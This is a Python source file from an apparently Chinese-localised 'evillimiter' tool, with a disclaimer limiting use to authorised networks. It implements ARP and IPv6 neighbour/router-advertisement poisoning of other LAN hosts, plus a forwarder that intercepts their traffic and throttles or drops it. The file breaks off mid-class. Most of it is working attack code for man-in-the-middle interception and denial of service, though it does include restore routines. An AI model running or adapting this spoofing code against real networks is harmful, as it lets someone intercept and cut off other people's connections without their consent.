# ==========================================================================
# 【免责声明】本项目仅限在拥有或已获明确授权的网络和设备上使用。
# 在适用法律允许的最大范围内，安装、使用本软件、本项目源代码或衍生作品所产生的
# 一切风险、损失与后果，均由使用者自行承担，与本项目作者、贡献者、维护者及
# 分发者无关。完整条款见 LICENSE-EULA.txt 与 DISCLAIMER.md。
# ==========================================================================
"""数据面核心：用户态转发整形、限速策略、ARP/NDP 欺骗、流量监控与重连监控。

Windows 的转发与整形由 WindowsForwarder 在用户态完成；Linux 继续使用
tc/iptables（TcLimiter）。所有后台线程均可停止，退出时会先恢复网络再关闭套接字。
"""
import collections
import ipaddress
import threading
import time

from scapy.all import (  # pylint: disable=no-name-in-module
    Ether, IP, IPv6, ARP,
    ICMPv6ND_NA, ICMPv6ND_NS, ICMPv6ND_RA,
    ICMPv6NDOptDstLLAddr, ICMPv6NDOptSrcLLAddr,
    AsyncSniffer, conf, send,
)

import evillimiter.console as shell
from evillimiter.console import BROADCAST, BIN_TC, BIN_IPTABLES, IS_WINDOWS
from evillimiter.net import BitRate, ByteValue, mac_to_bytes, eui64_link_local


def _quiet_call(action, *args):
    """Best-effort cleanup: a failing close/stop/restore must not mask the original error."""
    try:
        return action(*args)
    except Exception:
        return None


def _v6_addresses(host):
    addrs = getattr(host, 'v6addrs', None)
    if addrs is None:
        addrs = set()
        host.v6addrs = addrs
    return addrs


class _Shaper(object):
    __slots__ = ('mode', 'rate', 'virtual_finish', 'queue', 'queued_bytes',
                 'seen', 'dropped')

    def __init__(self):
        self.mode = 'pass'          # 'pass' | 'limit' | 'block'
        self.rate = 0.0             # bit/s, used when mode == 'limit'
        self.virtual_finish = 0.0   # leaky bucket virtual finish time
        self.queue = collections.deque()
        self.queued_bytes = 0
        self.seen = 0
        self.dropped = 0

    def reset(self, mode='pass', rate=0.0):
        self.mode = mode
        self.rate = float(rate)
        self.virtual_finish = 0.0
        self.queue.clear()
        self.queued_bytes = 0


class WindowsForwarder(object):
    def __init__(self, interface, local_mac, gateway_mac, local_ip=None,
                 max_delay=1.0, burst_time=0.03, max_queue_bytes=512 * 1024):
        self.interface = interface
        self.local_mac = local_mac.lower()
        self.gateway_mac = gateway_mac.lower()
        self.local_ip = local_ip

        self._local_mac_b = mac_to_bytes(self.local_mac)
        self._gateway_mac_b = mac_to_bytes(self.gateway_mac)

        self._max_delay = max_delay
        self._burst_time = burst_time
        self._max_queue_bytes = max_queue_bytes

        self._lock = threading.RLock()
        self._condition = threading.Condition(self._lock)
        self._send_lock = threading.Lock()

        self._hosts = {}        # host ip -> Host (IPv4 lookup)
        self._mac_host = {}     # host mac (lower) -> Host (IPv6 / MAC lookup)
        self._host_mac_b = {}   # host ip -> host mac bytes (cached for download rewrite)
        self._v6_host = {}      # host ipv6 address -> Host (download lookup)
        self._buckets = {}      # (host ip, 'up' | 'down') -> _Shaper
        self._active = set()    # bucket keys whose queue is non-empty

        self._running = False
        self._sniffer = None
        self._sender_thread = None
        self._out = None

        self.stats = {
            'seen': 0,
            'ipv4': 0,
            'ipv6': 0,
            'up_seen': 0,
            'down_seen': 0,
            'forwarded': 0,
            'up_forwarded': 0,
            'down_forwarded': 0,
            'delayed': 0,
            'dropped': 0,
            'up_dropped': 0,
            'down_dropped': 0,
            'errors': 0,
        }

    # ------------------------------------------------------------------ lifecycle

    def start(self):
        with self._lock:
            if self._running:
                return

        sock = conf.L2socket(iface=self.interface)
        try:
            sniffer = AsyncSniffer(
                iface=self.interface,
                filter='ip or ip6',
                prn=self._handle_packet,
                store=False,
                promisc=False,
            )
            sniffer.start()
        except Exception:
            _quiet_call(sock.close)
            raise

        with self._condition:
            if self._running:
                _quiet_call(sniffer.stop)
                _quiet_call(sock.close)
                return
            self._out = sock
            self._sniffer = sniffer
            self._running = True
            self._sender_thread = threading.Thread(
                target=self._sender_loop, name='evillimiter-shaper', daemon=True)
            self._sender_thread.start()

    def stop(self):
        with self._condition:
            self._running = False
            self._discard_all_queues_locked()
            sniffer, self._sniffer = self._sniffer, None
            thread, self._sender_thread = self._sender_thread, None
            self._condition.notify_all()

        if sniffer is not None:
            _quiet_call(sniffer.stop)
        if thread is not None and thread is not threading.current_thread():
            thread.join(timeout=2.0)

        with self._lock:
            sock, self._out = self._out, None
            self._hosts.clear()
            self._mac_host.clear()
            self._host_mac_b.clear()
            self._v6_host.clear()
            self._buckets.clear()
            self._active.clear()
        if sock is not None:
            _quiet_call(sock.close)

    # ------------------------------------------------------------------ host table

    def _seed_v6(self, host):
        addrs = _v6_addresses(host)
        ll = eui64_link_local(host.mac.lower())
        if ll:
            addrs.add(ll)
        for addr in addrs:
            self._v6_host[addr] = host

    def add_host(self, host):
        mac = host.mac.lower()
        with self._condition:
            self._hosts[host.ip] = host
            self._mac_host[mac] = host
            self._host_mac_b[host.ip] = mac_to_bytes(mac)
            for direction in ('up', 'down'):
                self._buckets.setdefault((host.ip, direction), _Shaper())
            self._seed_v6(host)

    def register_v6_address(self, host, addr):
        if not addr or addr == '::' or addr.startswith('ff'):
            return
        with self._condition:
            _v6_addresses(host).add(addr)
            self._v6_host[addr] = host

    def remove_host(self, host):
        with self._condition:
            if self._hosts.get(host.ip) is host:
                self._hosts.pop(host.ip, None)
            mac = host.mac.lower()
            if self._mac_host.get(mac) is host:
                self._mac_host.pop(mac, None)
            if host.ip in self._host_mac_b:
                self._host_mac_b.pop(host.ip, None)
            for direction in ('up', 'down'):
                key = (host.ip, direction)
                shaper = self._buckets.pop(key, None)
                if shaper is not None:
                    self._drop_queue_locked(key, shaper)
            for addr in list(getattr(host, 'v6addrs', ()) or ()):
                if self._v6_host.get(addr) is host:
                    self._v6_host.pop(addr, None)

    def replace_host(self, old_host, new_host):
        with self._condition:
            if self._hosts.get(old_host.ip) is old_host:
                self._hosts.pop(old_host.ip, None)
            old_mac = old_host.mac.lower()
            if self._mac_host.get(old_mac) is old_host:
                self._mac_host.pop(old_mac, None)
            if old_host.ip != new_host.ip:
                self._host_mac_b.pop(old_host.ip, None)

            new_mac = new_host.mac.lower()
            self._hosts[new_host.ip] = new_host
            self._mac_host[new_mac] = new_host
            self._host_mac_b[new_host.ip] = mac_to_bytes(new_mac)

            addrs = set(getattr(old_host, 'v6addrs', ()) or ())
            addrs |= set(getattr(new_host, 'v6addrs', ()) or ())
            new_host.v6addrs = addrs
            for addr in addrs:
                self._v6_host[addr] = new_host

            for direction in ('up', 'down'):
                old_key = (old_host.ip, direction)
                new_key = (new_host.ip, direction)
                shaper = self._buckets.pop(old_key, None)
                if old_key in self._active:
                    self._active.discard(old_key)
                    if shaper is not None and shaper.queue:
                        self._active.add(new_key)
                if shaper is not None:
                    self._buckets[new_key] = shaper
                else:
                    self._buckets.setdefault(new_key, _Shaper())

    # ------------------------------------------------------------------ policies

    def _drop_queue_locked(self, key, shaper):
        count = len(shaper.queue)
        if not count:
            return 0
        shaper.queue.clear()
        shaper.queued_bytes = 0
        shaper.dropped += count
        direction = key[1]
        self.stats['dropped'] += count
        self.stats[direction + '_dropped'] += count
        self._active.discard(key)
        return count

    def _discard_all_queues_locked(self):
        for key in list(self._active):
            shaper = self._buckets.get(key)
            if shaper is not None:
                self._drop_queue_locked(key, shaper)
        self._active.clear()

    def _apply(self, ip, direction, mode, rate=0.0):
        directions = ('up', 'down') if direction == 'both' else (direction,)
        flush = []
        with self._condition:
            for d in directions:
                key = (ip, d)
                shaper = self._buckets.get(key)
                if shaper is None:
                    if ip not in self._hosts:
                        continue
                    shaper = _Shaper()
                    self._buckets[key] = shaper

                if shaper.mode == mode and (mode != 'limit' or shaper.rate == float(rate)):
                    continue

                if shaper.queue:
                    if mode == 'pass' and self._running:
                        self._active.discard(key)
                        while shaper.queue:
                            _, frame, frame_direction = shaper.queue.popleft()
                            shaper.queued_bytes -= len(frame)
                            flush.append((frame, frame_direction))
                    else:
                        self._drop_queue_locked(key, shaper)
                shaper.reset(mode, rate)
            if flush:
                self._condition.notify_all()

        for frame, frame_direction in flush:
            self._send(frame, frame_direction)

    def set_limit(self, ip, direction, rate_bps):
        self._apply(ip, direction, 'limit', rate_bps)

    def set_block(self, ip, direction):
        self._apply(ip, direction, 'block')

    def clear(self, ip, direction='both'):
        self._apply(ip, direction, 'pass')

    def get_stats(self):
        with self._lock:
            return dict(self.stats)

    # ------------------------------------------------------------------ data plane

    def _handle_packet(self, pkt):
        if not self._running:
            return

        eth = pkt.getlayer(Ether)
        if eth is None:
            return

        src_mac = eth.src.lower()
        dst_mac = eth.dst.lower()
        if src_mac == self.local_mac or dst_mac != self.local_mac:
            return

        ip = pkt.getlayer(IP)
        ip6 = None if ip is not None else pkt.getlayer(IPv6)
        if ip is None and ip6 is None:
            return

        raw = bytes(pkt)
        now = time.monotonic()
        frame = None
        direction = None

        with self._condition:
            if not self._running:
                return

            if ip is not None:
                if self.local_ip is not None and ip.dst == self.local_ip:
                    return
                host = self._mac_host.get(src_mac)
                if host is not None and host.ip == ip.src:
                    key = (host.ip, 'up')
                    dst_b = self._gateway_mac_b
                else:
                    host = self._hosts.get(ip.dst)
                    if host is None or src_mac != self.gateway_mac:
                        return
                    key = (host.ip, 'down')
                    dst_b = self._host_mac_b.get(host.ip)
                family = 'ipv4'
            else:
                if src_mac == self.gateway_mac:
                    host = self._v6_host.get(ip6.dst)
                    if host is None:
                        return
                    key = (host.ip, 'down')
                    dst_b = self._host_mac_b.get(host.ip)
                else:
                    host = self._mac_host.get(src_mac)
                    if host is None:
                        return
                    key = (host.ip, 'up')
                    dst_b = self._gateway_mac_b
                    s6 = ip6.src
                    if s6 and s6 != '::' and not s6.startswith('ff'):
                        _v6_addresses(host).add(s6)
                        self._v6_host[s6] = host
                family = 'ipv6'

            if dst_b is None:
                return

            direction = key[1]
            shaper = self._buckets.get(key)
            if shaper is not None:
                shaper.seen += 1
            mode = shaper.mode if shaper is not None else 'pass'

            self.stats['seen'] += 1
            self.stats[family] += 1
            self.stats[direction + '_seen'] += 1

            if mode == 'block':
                if shaper is not None:
                    shaper.dropped += 1
                self.stats['dropped'] += 1
                self.stats[direction + '_dropped'] += 1
                return

            frame = dst_b + self._local_mac_b + raw[12:]
            if mode == 'limit' and shaper is not None and shaper.rate > 0:
                length_bits = len(raw) * 8
                if shaper.virtual_finish < now - self._burst_time:
                    shaper.virtual_finish = now - self._burst_time
                due = shaper.virtual_finish + length_bits / shaper.rate
                if ((due - now) > self._max_delay
                        or (shaper.queued_bytes + len(frame)) > self._max_queue_bytes):
                    shaper.dropped += 1
                    self.stats['dropped'] += 1
                    self.stats[direction + '_dropped'] += 1
                    return
                shaper.virtual_finish = due
                if due > now:
                    if not shaper.queue:
                        self._active.add(key)
                    shaper.queue.append((due, frame, direction))
                    shaper.queued_bytes += len(frame)
                    self.stats['delayed'] += 1
                    self._condition.notify()
                    return

        self._send(frame, direction)

    def _sender_loop(self):
        while True:
            with self._condition:
                due_frames = []
                while self._running and not due_frames:
                    now = time.monotonic()
                    next_due = None
                    for key in tuple(self._active):
                        shaper = self._buckets.get(key)
                        if shaper is None or not shaper.queue:
                            self._active.discard(key)
                            continue
                        queue = shaper.queue
                        while queue and queue[0][0] <= now:
                            _, frame, direction = queue.popleft()
                            shaper.queued_bytes -= len(frame)
                            due_frames.append((frame, direction))
                        if queue:
                            due_at = queue[0][0]
                            if next_due is None or due_at < next_due:
                                next_due = due_at
                        else:
                            self._active.discard(key)
                    if due_frames:
                        break
                    if next_due is None:
                        # Bounded idle wait also notices direct _running=False changes in tests.
                        self._condition.wait(timeout=0.5)
                    else:
                        self._condition.wait(timeout=max(0.0, next_due - now))
                if not self._running and not due_frames:
                    return

            for frame, direction in due_frames:
                self._send(frame, direction)

    def _send(self, frame, direction=None):
        sock = self._out
        if sock is None:
            return
        try:
            with self._send_lock:
                sock.send(frame)
            with self._lock:
                self.stats['forwarded'] += 1
                if direction:
                    self.stats[direction + '_forwarded'] += 1
        except Exception:
            with self._lock:
                self.stats['errors'] += 1


class Direction:
    NONE = 0
    OUTGOING = 1
    INCOMING = 2
    BOTH = 3

    @staticmethod
    def pretty_direction(direction):
        if direction == Direction.OUTGOING:
            return '上传'
        if direction == Direction.INCOMING:
            return '下载'
        if direction == Direction.BOTH:
            return '上传 / 下载'
        return '-'

    @staticmethod
    def names(direction):
        names = []
        if direction & Direction.OUTGOING:
            names.append('up')
        if direction & Direction.INCOMING:
            names.append('down')
        return names


class _PolicyLimiter(object):
    """Shared per-host policy state; subclasses only implement the data-plane hooks."""

    def __init__(self):
        self._host_dict = {}
        self._host_dict_lock = threading.RLock()

    def get_policy(self, host):
        with self._host_dict_lock:
            info = self._host_dict.get(host)
            return dict(info) if info is not None else None

    def policy_hosts(self):
        with self._host_dict_lock:
            return list(self._host_dict)

    @staticmethod
    def _rate_bps(rate):
        return rate.rate if hasattr(rate, 'rate') else int(rate)

    @staticmethod
    def _sync_flags(host, info):
        mode = info['mode'] if info is not None else None
        host.limited = (mode == 'limit')
        host.blocked = (mode == 'block')

    def limit(self, host, direction, rate):
        bps = self._rate_bps(rate)
        if bps <= 0:
            raise ValueError('限速速率必须大于 0')
        self._replace_policy(host, {'mode': 'limit', 'rate': bps, 'direction': direction})

    def block(self, host, direction):
        self._replace_policy(host, {'mode': 'block', 'rate': None, 'direction': direction})

    def unlimit(self, host, direction):
        with self._host_dict_lock:
            old = self._host_dict.get(host)
            if old is None:
                return
            remaining = old['direction'] & ~direction
            if remaining == old['direction']:
                return
            if remaining == 0:
                self._remove_policy(host, old)
                self._host_dict.pop(host, None)
                self._sync_flags(host, None)
            else:
                updated = dict(old)
                updated['direction'] = remaining
                self._disable_directions(host, old, direction & old['direction'])
                self._host_dict[host] = updated
                self._sync_flags(host, updated)

    def replace(self, old_host, new_host):
        with self._host_dict_lock:
            info = self._host_dict.pop(old_host, None)
            if info is None:
                return
            self._migrate_policy(old_host, new_host, info)
            self._host_dict[new_host] = info
            self._sync_flags(old_host, None)
            self._sync_flags(new_host, info)


class TcLimiter(_PolicyLimiter):
    """Linux limiter using tc htb classes and iptables marks/drops."""

    def __init__(self, interface, forwarder=None):
        super().__init__()
        self.interface = interface
        self._used_ids = set()

    def _alloc_id(self):
        with self._host_dict_lock:
            id_ = 1
            while id_ in self._used_ids:
                id_ += 1
            self._used_ids.add(id_)
            return id_

    def _add_direction(self, host, info, direction):
        id_ = self._alloc_id()
        info.setdefault('ids', {})[direction] = id_
        ip = host.ip
        if info['mode'] == 'limit':
            rate = info['rate']
            burst = int(rate * 1.1)
            shell.execute_suppressed(
                '{} class add dev {} parent 1:0 classid 1:{} htb rate {} burst {}'.format(
                    BIN_TC, self.interface, id_, rate, burst))
            shell.execute_suppressed(
                '{} filter add dev {} parent 1:0 protocol ip prio {id} handle {id} fw flowid 1:{id}'.format(
                    BIN_TC, self.interface, id=id_))
            if direction == 'up':
                shell.execute_suppressed(
                    '{} -t mangle -A POSTROUTING -s {} -j MARK --set-mark {}'.format(
                        BIN_IPTABLES, ip, id_))
            else:
                shell.execute_suppressed(
                    '{} -t mangle -A PREROUTING -d {} -j MARK --set-mark {}'.format(
                        BIN_IPTABLES, ip, id_))
        elif direction == 'up':
            shell.execute_suppressed(
                '{} -t filter -A FORWARD -s {} -j DROP'.format(BIN_IPTABLES, ip))
        else:
            shell.execute_suppressed(
                '{} -t filter -A FORWARD -d {} -j DROP'.format(BIN_IPTABLES, ip))

    def _remove_direction(self, host, info, direction):
        ids = info.setdefault('ids', {})
        id_ = ids.get(direction)
        if id_ is None:
            return
        ip = host.ip
        if info['mode'] == 'limit':
            shell.execute_suppressed(
                '{} filter del dev {} parent 1:0 prio {}'.format(BIN_TC, self.interface, id_))
            shell.execute_suppressed(
                '{} class del dev {} parent 1:0 classid 1:{}'.format(BIN_TC, self.interface, id_))
            if direction == 'up':
                shell.execute_suppressed(
                    '{} -t mangle -D POSTROUTING -s {} -j MARK --set-mark {}'.format(
                        BIN_IPTABLES, ip, id_))
            else:
                shell.execute_suppressed(
                    '{} -t mangle -D PREROUTING -d {} -j MARK --set-mark {}'.format(
                        BIN_IPTABLES, ip, id_))
        elif direction == 'up':
            shell.execute_suppressed(
                '{} -t filter -D FORWARD -s {} -j DROP'.format(BIN_IPTABLES, ip))
        else:
            shell.execute_suppressed(
                '{} -t filter -D FORWARD -d {} -j DROP'.format(BIN_IPTABLES, ip))
        ids[direction] = None
        with self._host_dict_lock:
            self._used_ids.discard(id_)

    def _remove_policy(self, host, info):
        for direction in list(info.get('ids', {})):
            self._remove_direction(host, info, direction)

    def _disable_directions(self, host, info, directions):
        for direction in Direction.names(directions):
            self._remove_direction(host, info, direction)

    def _replace_policy(self, host, new_info):
        with self._host_dict_lock:
            old = self._host_dict.pop(host, None)
            if old is not None:
                self._remove_policy(host, old)
            info = dict(new_info)
            info['ids'] = {}
            for direction in Direction.names(info['direction']):
                self._add_direction(host, info, direction)
            self._host_dict[host] = info
            self._sync_flags(host, info)

    def _migrate_policy(self, old_host, new_host, info):
        self._remove_policy(old_host, info)
        info['ids'] = {}
        for direction in Direction.names(info['direction']):
            self._add_direction(new_host, info, direction)


class WindowsLimiter(_PolicyLimiter):
    """Translate limiter operations into WindowsForwarder per-direction policies."""

    def __init__(self, interface, forwarder=None):
        if forwarder is None:
            raise ValueError('WindowsLimiter requires a WindowsForwarder instance')
        super().__init__()
        self.interface = interface
        self._forwarder = forwarder

    def _apply_forwarder_policy(self, host, info):
        self._forwarder.add_host(host)
        wanted = set(Direction.names(info['direction']))
        for direction in ('up', 'down'):
            if direction not in wanted:
                self._forwarder.clear(host.ip, direction)
            elif info['mode'] == 'block':
                self._forwarder.set_block(host.ip, direction)
            else:
                self._forwarder.set_limit(host.ip, direction, info['rate'])

    def _replace_policy(self, host, new_info):
        self._apply_forwarder_policy(host, new_info)
        with self._host_dict_lock:
            self._host_dict[host] = new_info
            self._sync_flags(host, new_info)

    def _disable_directions(self, host, old, directions):
        for direction in Direction.names(directions):
            self._forwarder.clear(host.ip, direction)

    def _remove_policy(self, host, old):
        self._forwarder.clear(host.ip, 'up')
        self._forwarder.clear(host.ip, 'down')

    def _migrate_policy(self, old_host, new_host, info):
        self._forwarder.replace_host(old_host, new_host)
        # Re-apply as well: if the caller removed old_host from the forwarder
        # before migrating (the reconnect callback used to do this), only a
        # fresh pass-through bucket exists at this point.
        self._apply_forwarder_policy(new_host, info)


Limiter = WindowsLimiter if IS_WINDOWS else TcLimiter


class ARPSpoofer(object):
    def __init__(self, interface, gateway_ip, gateway_mac, forwarder=None):
        self.interface = interface
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac.lower()

        self.interval = 2

        self._forwarder = forwarder
        self._win = forwarder is not None

        self._hosts = set()
        self._hosts_lock = threading.RLock()
        self._running = False
        self._thread = None
        self._stop_event = threading.Event()

        self._sock = None
        self._send_lock = threading.Lock()
        self._ctrl_sniffer = None

        self._mac_host = {}
        self._ip_host = {}

        self.local_mac = None
        self._local_mac_b = None
        self.gateway_ll = None

        if self._win:
            from evillimiter import net as winnet
            self.local_mac = (winnet.get_local_mac(interface) or '').lower() or None
            if self.local_mac:
                self._local_mac_b = mac_to_bytes(self.local_mac)
            self.gateway_ll = winnet.get_gateway_linklocal(interface)
            self.interval = 1.0

    # ------------------------------------------------------------------ host table

    def add(self, host):
        with self._hosts_lock:
            self._hosts.add(host)
            self._mac_host[host.mac.lower()] = host
            self._ip_host[host.ip] = host

        if self._forwarder is not None:
            self._forwarder.add_host(host)

        host.spoofed = True

        if self._win and self._running:
            _quiet_call(self._poison_host, host)

    def remove(self, host, restore=True):
        if restore and not _quiet_call(self._restore, host):
            # Keep host bookkeeping so a later release/stop can retry.
            raise RuntimeError('恢复 {} 的 ARP/NDP 失败'.format(host.ip))

        with self._hosts_lock:
            self._hosts.discard(host)
            mac = host.mac.lower()
            if self._mac_host.get(mac) is host:
                self._mac_host.pop(mac, None)
            if self._ip_host.get(host.ip) is host:
                self._ip_host.pop(host.ip, None)

        if self._forwarder is not None:
            self._forwarder.remove_host(host)

        host.spoofed = False

    # ------------------------------------------------------------------ lifecycle

    def start(self):
        if self._running:
            return

        if self._forwarder is not None:
            self._forwarder.start()

        self._stop_event = threading.Event()
        try:
            if self._win:
                self._sock = conf.L2socket(iface=self.interface)
                self._running = True
                self._thread = threading.Thread(
                    target=self._spoof_win, name='evillimiter-arp-win', daemon=True)
                self._thread.start()
                sniffer = AsyncSniffer(
                    iface=self.interface,
                    filter='arp or icmp6',
                    prn=self._handle_ctrl,
                    store=False,
                    promisc=False,
                )
                try:
                    sniffer.start()
                except Exception:
                    _quiet_call(sniffer.stop)
                else:
                    self._ctrl_sniffer = sniffer
                return

            self._running = True
            self._thread = threading.Thread(
                target=self._spoof, name='evillimiter-arp', daemon=True)
            self._thread.start()
        except Exception:
            self.stop()
            raise

    def stop(self):
        self._running = False
        self._stop_event.set()

        thread, self._thread = self._thread, None
        if thread is not None and thread is not threading.current_thread():
            thread.join(timeout=max(2.0, float(self.interval) + 0.5))

        if self._ctrl_sniffer is not None:
            sniffer, self._ctrl_sniffer = self._ctrl_sniffer, None
            _quiet_call(sniffer.stop)

        # Periodic poisoning is now stopped and the socket is still open, so the
        # restore frames can actually reach the victims before cleanup.
        with self._hosts_lock:
            hosts = list(self._hosts)
        failed = []
        for host in hosts:
            if not _quiet_call(self._restore, host):
                failed.append(host.ip)
            host.spoofed = False

        with self._hosts_lock:
            self._hosts.clear()
            self._mac_host.clear()
            self._ip_host.clear()

        if self._sock is not None:
            sock, self._sock = self._sock, None
            _quiet_call(sock.close)

        if self._forwarder is not None:
            self._forwarder.stop()

        if failed:
            raise RuntimeError('退出时恢复 {} 台设备的 ARP/NDP 失败：{}'.format(
                len(failed), ', '.join(failed)))

    # ------------------------------------------------------------------ linux

    def _spoof(self):
        while self._running:
            with self._hosts_lock:
                hosts = list(self._hosts)

            for host in hosts:
                if not self._running:
                    break
                _quiet_call(self._send_spoofed_packets, host)

            if self._stop_event.wait(self.interval):
                break

    def _send_spoofed_packets(self, host):
        packets = [
            ARP(op=2, psrc=host.ip, pdst=self.gateway_ip, hwdst=self.gateway_mac),
            ARP(op=2, psrc=self.gateway_ip, pdst=host.ip, hwdst=host.mac),
        ]
        for packet in packets:
            send(packet, verbose=0, iface=self.interface)

    def _restore(self, host):
        if self._win:
            return self._restore_win(host)
        packets = [
            ARP(op=2, psrc=host.ip, hwsrc=host.mac, pdst=self.gateway_ip, hwdst=BROADCAST),
            ARP(op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac, pdst=host.ip, hwdst=BROADCAST),
        ]
        restored = True
        for packet in packets:
            try:
                send(packet, verbose=0, iface=self.interface, count=3)
            except Exception:
                restored = False
        return restored

    # ------------------------------------------------------------------ windows (ARP + IPv6 NDP)

    def _send_frame(self, pkt):
        sock = self._sock
        if sock is None:
            return False
        try:
            data = pkt if isinstance(pkt, (bytes, bytearray)) else bytes(pkt)
            with self._send_lock:
                sock.send(data)
            return True
        except Exception:
            return False

    def _spoof_win(self):
        while self._running:
            with self._hosts_lock:
                hosts = list(self._hosts)

            for host in hosts:
                if not self._running:
                    break
                try:
                    self._poison_host(host)
                except Exception:
                    pass

            if self._stop_event.wait(self.interval):
                break

    def _poison_host(self, host):
        if not self._win or self.local_mac is None:
            return
        self._send_frame(self._arp_to_host(host))
        self._send_frame(self._arp_to_gateway(host))
        self._send_nd_poison(host)

    # ---- ARP -----------------------------------------------------------

    def _arp_to_host(self, host):
        return (Ether(src=self.local_mac, dst=host.mac) /
                ARP(op=2, hwsrc=self.local_mac, psrc=self.gateway_ip,
                    hwdst=host.mac, pdst=host.ip))

    def _arp_to_gateway(self, host):
        return (Ether(src=self.local_mac, dst=self.gateway_mac) /
                ARP(op=2, hwsrc=self.local_mac, psrc=host.ip,
                    hwdst=self.gateway_mac, pdst=self.gateway_ip))

    # ---- IPv6 NDP ------------------------------------------------------

    def _host_ll(self, host):
        addrs = getattr(host, 'v6addrs', None) or ()
        lls = [a for a in addrs if a.lower().startswith('fe80')]
        pool = lls if lls else list(addrs)
        if not pool:
            return None
        pool = sorted(pool)
        return pool[0]

    def _na_to_host(self, host, solicited=0, lladdr=None):
        dst_ll = self._host_ll(host)
        if not dst_ll or not self.gateway_ll:
            return None
        return (Ether(src=self.local_mac, dst=host.mac) /
                IPv6(src=self.gateway_ll, dst=dst_ll, hlim=255) /
                ICMPv6ND_NA(tgt=self.gateway_ll, R=0, S=solicited, O=1) /
                ICMPv6NDOptDstLLAddr(lladdr=lladdr or self.local_mac))

    def _ra_to_host(self, host, lladdr=None):
        dst_ll = self._host_ll(host)
        if not dst_ll or not self.gateway_ll:
            return None
        return (Ether(src=self.local_mac, dst=host.mac) /
                IPv6(src=self.gateway_ll, dst=dst_ll, hlim=255) /
                ICMPv6ND_RA(chlim=64, M=0, O=0, routerlifetime=1800,
                            reachabletime=0, retranstimer=0) /
                ICMPv6NDOptSrcLLAddr(lladdr=lladdr or self.local_mac))

    def _na_to_gateway(self, host, target, solicited=0, lladdr=None):
        if not self.gateway_ll:
            return None
        return (Ether(src=self.local_mac, dst=self.gateway_mac) /
                IPv6(src=target, dst=self.gateway_ll, hlim=255) /
                ICMPv6ND_NA(tgt=target, R=0, S=solicited, O=1) /
                ICMPv6NDOptDstLLAddr(lladdr=lladdr or self.local_mac))

    def _send_nd_poison(self, host):
        if not self.gateway_ll:
            return
        addrs = getattr(host, 'v6addrs', None)
        if not addrs:
            return
        na = self._na_to_host(host)
        if na is not None:
            self._send_frame(na)
            ra = self._ra_to_host(host)
            if ra is not None:
                self._send_frame(ra)
        for addr in list(addrs):
            if not addr or addr.lower().startswith('ff'):
                continue
            pkt = self._na_to_gateway(host, addr)
            if pkt is not None:
                self._send_frame(pkt)

    def _restore_win(self, host):
        if self.local_mac is None or self._sock is None:
            return False
        restored = True
        for _ in range(3):
            restored = self._send_frame(Ether(src=self.local_mac, dst=BROADCAST) /
                                        ARP(op=2, hwsrc=host.mac, psrc=host.ip,
                                            hwdst=BROADCAST, pdst=self.gateway_ip)) and restored
            restored = self._send_frame(Ether(src=self.local_mac, dst=BROADCAST) /
                                        ARP(op=2, hwsrc=self.gateway_mac, psrc=self.gateway_ip,
                                            hwdst=BROADCAST, pdst=host.ip)) and restored

        if not self.gateway_ll:
            return restored
        na_host = self._na_to_host(host, solicited=0, lladdr=self.gateway_mac)
        if na_host is not None:
            for _ in range(3):
                restored = self._send_frame(na_host) and restored
            ra_real = self._ra_to_host(host, lladdr=self.gateway_mac)
            if ra_real is not None:
                restored = self._send_frame(ra_real) and restored
        for addr in list(getattr(host, 'v6addrs', ()) or ()):
            if not addr or addr.lower().startswith('ff'):
                continue
            na_gw = self._na_to_gateway(host, addr, solicited=0, lladdr=host.mac)
            if na_gw is not None:
                for _ in range(3):
                    restored = self._send_frame(na_gw) and restored
        return restored

    # ---- reactive control plane (ARP/ICMPv6 sniffer) ---------------------

    def _handle_ctrl(self, pkt):
        if not self._running or not self._win:
            return
        try:
            self._ctrl_dispatch(pkt)
        except Exception:
            pass

    def _lookup_host_v6(self, addr):
        with self._hosts_lock:
            for host in self._hosts:
                if addr in (getattr(host, 'v6addrs', None) or ()):
                    return host
        return None

    def _ctrl_dispatch(self, pkt):
        eth = pkt.getlayer(Ether)
        if eth is None:
            return
        src_mac = eth.src.lower()
        if src_mac == self.local_mac:
            return

        arp = pkt.getlayer(ARP)
        if arp is not None:
            if arp.op != 1:
                return
            with self._hosts_lock:
                host = self._mac_host.get(src_mac)
                if host is not None and arp.pdst == self.gateway_ip:
                    self._send_frame(self._arp_to_host(host))
                    self._send_frame(self._arp_to_host(host))
                    return
                if src_mac == self.gateway_mac:
                    target = self._ip_host.get(arp.pdst)
                    if target is not None:
                        self._send_frame(self._arp_to_gateway(target))
                        self._send_frame(self._arp_to_gateway(target))
            return

        ip6 = pkt.getlayer(IPv6)
        if ip6 is None:
            return
        src6 = ip6.src

        host = self._mac_host.get(src_mac)
        if host is not None and src6 and src6 != '::' and not src6.lower().startswith('ff'):
            addrs = _v6_addresses(host)
            if src6 not in addrs:
                addrs.add(src6)
                if self._forwarder is not None:
                    self._forwarder.register_v6_address(host, src6)

        ns = pkt.getlayer(ICMPv6ND_NS)
        if ns is not None:
            target = ns.tgt
            if host is not None and self.gateway_ll and target == self.gateway_ll:
                na = self._na_to_host(host, solicited=1)
                if na is not None:
                    self._send_frame(na)
                    self._send_frame(na)
            elif src_mac == self.gateway_mac:
                target_host = self._lookup_host_v6(target)
                if target_host is not None:
                    na = self._na_to_gateway(target_host, target, solicited=1)
                    if na is not None:
                        self._send_frame(na)
                        self._send_frame(na)
            return

        na_pkt = pkt.getlayer(ICMPv6ND_NA)
        if na_pkt is not None:
            if src_mac == self.gateway_mac and self.gateway_ll and na_pkt.tgt == self.gateway_ll:
                with self._hosts_lock:
                    hosts = list(self._hosts)
                for host in hosts:
                    packet = self._na_to_host(host, solicited=0)
                    if packet is not None:
                        self._send_frame(packet)
            return

        ra_pkt = pkt.getlayer(ICMPv6ND_RA)
        if ra_pkt is not None and src_mac == self.gateway_mac:
            with self._hosts_lock:
                hosts = list(self._hosts)
            for host in hosts:
                packet = self._na_to_host(host, solicited=0)
                if packet is not None:
                    self._send_frame(packet)
                packet = self._ra_to_host(host)
                if packet is not None:
                    self._send_frame(packet)


class BandwidthMonitor(object):
    class BandwidthMonitorResult(object):
        __slots__ = ('upload_rate', 'upload_total_size', 'upload_total_count',
                     'download_rate', 'download_total_size', 'download_total_count')

        def __init__(self, upload_rate=0, upload_bytes=0, upload_count=0,
                     download_rate=0, download_bytes=0, download_count=0):
            self.upload_rate = BitRate(upload_rate)
            self.upload_total_size = ByteValue(upload_bytes)
            self.upload_total_count = upload_count
            self.download_rate = BitRate(download_rate)
